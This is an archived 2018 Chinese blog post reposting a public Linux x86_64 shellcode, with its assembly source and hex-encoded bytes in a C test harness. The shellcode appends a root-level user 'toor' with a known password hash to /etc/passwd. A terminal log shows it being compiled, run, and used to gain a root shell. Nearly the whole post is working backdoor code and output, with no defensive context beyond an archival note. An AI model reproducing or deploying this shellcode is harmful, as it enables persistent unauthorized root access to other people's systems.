---
title: linux_BackDoor
author: Demon
blog_name: Demon
blog_url: https://www.ggsec.cn/
source_url: https://www.ggsec.cn/linux-BackDoor.html
published_at: '2018-08-13'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- ATT&CK
- linux
summary: <https://www.exploit-db.com/exploits/45185/?rss>
license: 版权归原作者所有
content_hash: sha256:08e0981487cbfcb6c31eac85bb23f1073474de262402794c4241485688eeeb10
---

> **原文标题**：linux_BackDoor
> **作者 / 博客**：Demon（[Demon](https://www.ggsec.cn/)）
> **原文链接**：<https://www.ggsec.cn/linux-BackDoor.html>
> **发布日期**：2018-08-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1534161053540.jpg)

```stylus
; Title: add root user (toor:toor)
; Date: 20180811
; Author: epi <epibar052@gmail.com>
;   https://epi052.gitlab.io/notes-to-self/
; Tested on: linux/x86_64 (SMP CentOS-7 3.10.0-862.2.3.el7.x86_64 GNU/Linux)
;
; Shellcode Length: 99 bytes
; Action: Adds a user into /etc/passwd with the following information
;           username:   toor
;           password:   toor
;           uid:        0
;           gid:        0
;           home:       /root
;           shell:      /bin/sh
;
;           toor:sXuCKi7k3Xh/s:0:0::/root:/bin/sh

global _start

section .text
_start:
    ; #define __NR_open 2
    ; int open(const char *pathname, int flags);
    ; rax -> 2
    ; rdi -> /etc/passwd
    ; rsi -> 0x401
    ;
    ; >>> hex(os.O_WRONLY ^ os.O_APPEND)
    ; 0x401
    xor ebx, ebx
    mul ebx                         ; rax|rdx -> 0x0
    push rax
    mov ebx, 0x647773ff             ; swd
    shr ebx, 0x08
    push rbx
    mov rbx, 0x7361702f6374652f     ; /etc/pas
    push rbx
    mov rdi, rsp                    ; rdi -> /etc/passwd
    xchg esi, edx                   ; swap registers to zero out rsi
    mov si, 0x401                   ; rsi -> O_WRONLY|O_APPEND
    add al, 0x2                     ; rax -> 2 (open)
    syscall                         ; open

    xchg rdi, rax                   ; save returned fd

    jmp short get_entry_address     ; start jmp-call-pop

write_entry:
    ; #define __NR_write 1
    ; ssize_t write(int fd, const void *buf, size_t count);
    ; rax -> 1
    ; rdi -> results of open syscall
    ; rsi -> user's entry
    ; rdx -> len of user's entry
    pop rsi                         ; end jmp-call-pop, rsi -> user's entry
    push 0x1
    pop rax                         ; rax -> 1
    push 38                         ; length + 1 for newline
    pop rdx                         ; rdx -> length of user's entry
    syscall                         ; write

    ; #define __NR_exit 60
    ; void _exit(int status);
    ; rax -> 60
    ; rdi -> don't care
    push 60
    pop rax
    syscall                         ; OS will handle closing fd at exit

get_entry_address:
    call write_entry
    user_entry: db "toor:sXuCKi7k3Xh/s:0:0::/root:/bin/sh",0xa
    ; if the user_entry above is modified, change the _count_ argument in the write call to match the new length
    ; openssl passwd -crypt
    ; Password: toor
    ; Verifying - Password: toor
    ; sXuCKi7k3Xh/s

; Skeleton for testing
;
; gcc -fno-stack-protector -z execstack shellcode-skeleton.c -o shellcode-skeleton
;
; #include <stdio.h>
; #include <string.h>
;
; unsigned char shellcode[] = \
; "\x31\xdb\xf7\xe3\x50\xbb\xff\x73\x77\x64\xc1\xeb\x08\x53\x48\xbb\x2f\x65\x74\x63\x2f\x70\x61\x73\x53\x48\x89\xe7\x87\xf2\x66\xbe\x01\x04\x04\x02\x0f\x05\x48\x97\xeb\x0e\x5e\x6a\x01\x58\x6a\x26\x5a\x0f\x05\x6a\x3c\x58\x0f\x05\xe8\xed\xff\xff\xff\x74\x6f\x6f\x72\x3a\x73\x58\x75\x43\x4b\x69\x37\x6b\x33\x58\x68\x2f\x73\x3a\x30\x3a\x30\x3a\x3a\x2f\x72\x6f\x6f\x74\x3a\x2f\x62\x69\x6e\x2f\x73\x68\x0a";
;
; int main() {
;   printf("Shellcode length: %zu\n", strlen(shellcode));
;   int (*ret)() = (int(*)())shellcode;
;   ret();
; }
```

<https://www.exploit-db.com/exploits/45185/?rss>

```stylus
root@demon:~# deluser demon
正在删除用户 'demon'...
警告：组"demon"没有其他成员了。
完成。
root@demon:~# su demon
没有用户“demon”的密码项
root@demon:~# nasm -f elf64 -o demon.o 45185.asm
root@demon:~# ld -o demon demon.o
root@demon:~# ./demon
root@demon:~# su toor
# whoami
root
# exit
root@demon:~# deluser toor
警告：您正要删除 root 帐号(uid为0)
这个是普遍不被需要的，因为它可能引起整个系统无法使用
如果您真的要这样做，请使用deluser 命令，并且用--force 参数
现在停止，没有任何操作被执行
root@demon:~# deluser --force  toor
正在删除用户 'toor'...
警告：组""没有其他成员了。
userdel: user toor is currently used by process 1
/usr/sbin/deluser："/usr/sbin/userdel toor"返回错误代码 8，退出。
root@demon:~# su toor
#
```
